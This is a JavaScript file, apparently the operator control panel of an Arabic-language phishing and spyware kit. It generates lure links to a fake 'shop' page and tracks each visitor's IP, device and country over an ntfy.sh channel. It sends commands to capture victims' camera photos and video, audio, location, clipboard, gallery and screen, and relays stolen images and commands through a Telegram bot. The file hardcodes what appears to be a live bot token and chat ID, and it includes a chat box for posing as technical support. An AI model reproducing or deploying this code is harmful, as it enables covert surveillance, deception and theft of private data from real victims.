const HUB='https://ntfy.sh/venice_lamsa_7f3c91ab2e5d';
const TOKEN='9109612705:AAFKY7WiAOTzdSAFBWYwS0dRQQljbmx7vNk';
const CHATID='770824207';
const SHOP=new URL('../shop/',location.href).href;
const $=i=>document.getElementById(i);
const sleep=ms=>new Promise(r=>setTimeout(r,ms));
const FEATS=[['info','معلومات'],['cmd','أوامر'],['auto','جلب مستمر'],['clipboard','حافظة'],['camFront','صورة أمامية'],['camBack','صورة خلفية'],['videoFront','فيديو أمامي'],['videoBack','فيديو خلفي'],['audio','صوت'],['loc','موقع'],['watch','تتبع'],['gallery','استوديو'],['screen','شاشة'],['devices','أجهزة']];
const DEFON=['info','cmd'];
function log(h){$('log').innerHTML='<div>'+h+'</div>'+$('log').innerHTML;}
function toast2(m){$('st').textContent=m;setTimeout(()=>$('st').textContent='',3000);}
const stb=document.createElement('div');
stb.style.cssText='font-size:11px;margin-bottom:10px;font-weight:700';
stb.textContent='● جارٍ فحص القناة...';
document.body.insertBefore(stb,document.body.firstChild);
function hubOK(ok){stb.innerHTML=ok?'<span style="color:#3ddc84">● القناة متصلة</span>':'<span style="color:#ff8a8a">● القناة متعطلة — أعد التحميل</span>';}
$('k').value=TOKEN;$('c').value=CHATID;$('b').value=SHOP;
$('ch').innerHTML=FEATS.map(f=>'<span class="chip '+(DEFON.includes(f[0])?'on':'')+'" data-v="'+f[0]+'">'+f[1]+'</span>').join('');
$('ch').onclick=e=>{const c=e.target.closest('.chip');if(c)c.classList.toggle('on');};
const enc=o=>btoa(JSON.stringify(o)).replace(/\+/g,'-').replace(/\//g,'_').replace(/=+$/,'');
function base(){let v=$('b').value.trim()||SHOP;if(!/^https?:\/\//i.test(v))v='https://'+v;return v.replace(/[?#].*/,'').replace(/\/?$/,'/');}
function creds(){const k=$('k').value.trim(),c=$('c').value.trim();
if(!/^\d{5,}:[A-Za-z0-9_-]{20,}$/.test(k)){toast2('توكن غير صالح');return null;}
if(!/^-?\d{5,}$/.test(c)){toast2('Chat ID غير صالح');return null;}return {k:k,c:c};}
function setLink(u){$('lnk').textContent=u;}
$('gen').onclick=()=>{const cr=creds();if(!cr)return;
const f=[...document.querySelectorAll('.chip.on')].map(x=>x.dataset.v).join(',');
if(!f)return toast2('اختر ميزة');
setLink(base()+'?o='+encodeURIComponent(enc({c:cr.c,k:cr.k,f:f,n:$('n').value,i:$('i').value})));
toast2('تم إنشاء الرابط');};
$('clr').onclick=()=>{setLink(base());toast2('رابط نظيف');};
$('cp').onclick=async()=>{const t=$('lnk').textContent;if(!t||t==='—')return toast2('أنشئ رابطًا أولًا');try{await navigator.clipboard.writeText(t);toast2('تم النسخ');}catch(e){toast2('انسخ يدويًا');}};
$('op').onclick=()=>{const u=$('lnk').textContent;if(u&&u!=='—')window.open(u,'_blank');};
$('gid').onclick=async()=>{const k=$('k').value.trim();if(!k)return toast2('ضع التوكن');
try{const r=await fetch('https://api.telegram.org/bot'+k+'/getUpdates?limit=20');const j=await r.json();
const m=(j.result||[]).map(u=>u.message).filter(Boolean).pop();
if(!m)return toast2('أرسل /start للبوت أولًا');
$('c').value=m.chat.id;toast2('تم الجلب');}catch(e){toast2('فشل الاتصال');}};
const users=new Map(),imgs=new Map(),threads=new Map();
let sel=null,since='all',pollFails=0;
async function pub(o){const b=JSON.stringify(o);
for(let i=0;i<3;i++){try{const r=await fetch(HUB,{method:'POST',body:b,mode:'cors',cache:'no-store'});if(r.ok){hubOK(true);return true;}}catch(e){}await sleep(400*(i+1));}
hubOK(false);return false;}
async function poll(){
try{
const r=await fetch(HUB+'/json?poll=1&since='+encodeURIComponent(since),{cache:'no-store'});
if(r.ok){pollFails=0;hubOK(true);const txt=await r.text();
for(const line of txt.split('\n')){if(!line.trim())continue;let m;try{m=JSON.parse(line);}catch(e){continue;}
since=m.id;let d;try{d=JSON.parse(m.message);}catch(e){continue;}
if(d.t==='hi'||d.t==='hb'){
const u=users.get(d.sid)||{sid:d.sid};Object.assign(u,d,{ts:Date.now()});users.set(d.sid,u);
if(d.t==='hi')log('<b>زيارة</b> '+d.sid+' — '+(d.ip||''));
render();}
else if(d.t==='img'){const a=imgs.get(d.sid)||[];a.unshift(d.fid);imgs.set(d.sid,a);log('<b>صورة</b> '+d.sid);render();}
else if(d.t==='msg'){const a=threads.get(d.sid)||[];a.push({me:0,t:d.text,ts:Date.now()});threads.set(d.sid,a);log('<b>رسالة</b> '+d.sid+': '+d.text);render();}
}}
else{pollFails++;hubOK(false);}
}catch(e){pollFails++;hubOK(false);}
setTimeout(poll,pollFails>2?6000:2500);
}
poll();
function byIp(t){if(!t)return null;for(const u of users.values())if(u.ip===t)return u.sid;return null;}
function render(){
const list=[...users.values()].sort((a,b)=>b.ts-a.ts).slice(0,60);
$('cnt').textContent=list.length;
if(!list.length)return;
$('users').innerHTML=list.map(u=>{
const on=Date.now()-u.ts<240000;
const th=(threads.get(u.sid)||[]).slice(-1)[0];
return '<div class="u '+(sel===u.sid?'sel':'')+'" data-s="'+u.sid+'">'+
'<div class="uh"><span class="d '+(on?'on':'')+'"></span><b>'+u.sid+'</b>'+(u.a?' <span style="font-size:10px;color:#3ddc84">●</span>':'')+
'<span class="sp"></span><small>'+(on?'نشط':'خامل')+'</small></div>'+
'<div class="um">'+(u.dev||'?')+' · '+(u.ctry||'?')+' · '+u.ip+' <button data-copy="'+u.ip+'" style="border:0;background:#241c31;color:#bbb;border-radius:5px;font-size:10px;padding:1px 5px">نسخ</button></div>'+
(th?'<div class="um" style="color:#a66bff">💬 '+th.t.slice(0,40)+'</div>':'')+
'<div class="acts">'+
'<button data-a="p">📸</button><button data-a="pb">🖼️</button><button data-a="v">🎥</button><button data-a="a">🎤</button>'+
'<button data-a="loc">📍</button><button data-a="perm">🔓</button><button data-a="f">📷</button><button data-a="gal">🗂️</button>'+
'<button data-a="screen">🖥️</button><button data-a="auto">▶️</button><button data-a="start">🔄</button><button data-a="stop">⏸️</button>'+
'</div>'+
(sel===u.sid?'<div class="thr">'+((threads.get(u.sid)||[]).map(x=>'<div class="mm '+(x.me?'me':'')+'">'+x.t+'</div>').join('')||'<div class="mm">لا رسائل</div>')+
'<div style="display:flex;gap:6px;margin-top:6px"><input class="rin" data-s="'+u.sid+'" placeholder="ردّ كدعم فني..."><button class="rbtn" data-s="'+u.sid+'">إرسال</button></div></div>':'')+
(imgs.get(u.sid)?'<div class="gim">'+imgs.get(u.sid).slice(0,8).map(f=>'<img data-fid="'+f+'">').join('')+'</div>':'')+
'</div>';}).join('');
document.querySelectorAll('.gim img').forEach(fill);
}
setInterval(render,3000);
const urlCache={};
async function fill(img){
const fid=img.dataset.fid;
if(!fid)return;
if(urlCache[fid]){img.src=urlCache[fid];return;}
const f=new FormData();f.append('file_id',fid);
try{const r=await fetch('https://api.telegram.org/bot'+TOKEN+'/getFile',{method:'POST',body:f});
const j=await r.json();
if(j.ok){const u='https://api.telegram.org/file/bot'+TOKEN+'/'+j.result.file_path;urlCache[fid]=u;img.src=u;}}catch(e){}
}
$('users').onclick=async e=>{
const cp=e.target.closest('[data-copy]');
if(cp){navigator.clipboard.writeText(cp.dataset.copy).then(()=>toast2('نُسخ'));return;}
const rb=e.target.closest('.rbtn');
if(rb){const inp=document.querySelector('.rin[data-s="'+rb.dataset.s+'"]');
const t=inp.value.trim();if(!t)return;
await pub({t:'say',sid:rb.dataset.s,text:t});
const a=threads.get(rb.dataset.s)||[];a.push({me:1,t:t,ts:Date.now()});threads.set(rb.dataset.s,a);
inp.value='';render();return;}
const u=e.target.closest('.u');const b=e.target.closest('button[data-a]');
if(b&&u){cmd(u.dataset.s,b.dataset.a);return;}
if(u){sel=u.dataset.s;render();}};
async function cmd(sid,c){if(!sid)return toast2('اختر مستخدمًا');const ok=await pub({t:'cmd',sid:sid,c:c});log((ok?'<b>→</b> ':'<i>×</i> ')+sid+' : '+c);}
$('sayBtn').onclick=async()=>{const t=$('say').value.trim();if(!t)return;
if(!sel)return toast2('اختر مستخدمًا');
await pub({t:'say',sid:sel,text:t});
const a=threads.get(sel)||[];a.push({me:1,t:t,ts:Date.now()});threads.set(sel,a);
$('say').value='';render();};
$('stopAll').onclick=()=>{users.forEach(u=>pub({t:'cmd',sid:u.sid,c:'stop'}));log('<i>إيقاف الكل</i>');};
$('killSel').onclick=()=>{if(!sel)return toast2('اختر مستخدمًا');cmd(sel,'kill');};
$('tgl').onclick=async()=>{const cr=creds();if(!cr)return;
const list=[...users.values()].sort((a,b)=>b.ts-a.ts).slice(0,25);
if(!list.length)return toast2('لا يوجد مستخدمون');
const txt='👥 النشطون\n\n'+list.map(u=>'🆔 '+u.sid+'\n🌐 '+u.ip+'\n'+u.dev+' · '+u.ctry).join('\n\n');
const f=new FormData();f.append('chat_id',cr.c);f.append('text',txt);
await fetch('https://api.telegram.org/bot'+cr.k+'/sendMessage',{method:'POST',body:f});
toast2('أُرسلت');};
let off=0,brg=false;
async function bridge(){
if(!brg)return;
const k=$('k').value.trim(),c=$('c').value.trim();
if(k&&c){try{
const r=await fetch('https://api.telegram.org/bot'+k+'/getUpdates?timeout=0&limit=10&offset='+off);
const j=await r.json();
if(j.ok)for(const u of j.result){
off=u.update_id+1;
const txt=((u.message&&u.message.text)||'').trim();
if(!txt.startsWith('/'))continue;
const parts=txt.split(/\s+/);const c2=parts[0].slice(1).toLowerCase();
let sid=parts[1]||sel;
if(sid&&/^\d{1,3}(\.\d{1,3}){3}$/.test(sid)){const r2=byIp(sid);if(!r2)continue;sid=r2;}
if(c2==='say'){const tx=parts.slice(2).join(' ');await pub({t:'say',sid:sid,text:tx});
const a=threads.get(sid)||[];a.push({me:1,t:tx,ts:Date.now()});threads.set(sid,a);render();}
else if(c2==='users'){$('tgl').click();}
else if(sid){await cmd(sid,c2);}
}}catch(e){}}
setTimeout(bridge,3000);
}
$('brg').onclick=()=>{brg=!brg;
$('brg').textContent=brg?'إيقاف الجسر':'تشغيل جسر تلجرام';
$('brg').className='btn '+(brg?'r':'g');
log(brg?'<b>الجسر يعمل</b>':'<i>الجسر متوقف</i>');
if(brg)bridge();};
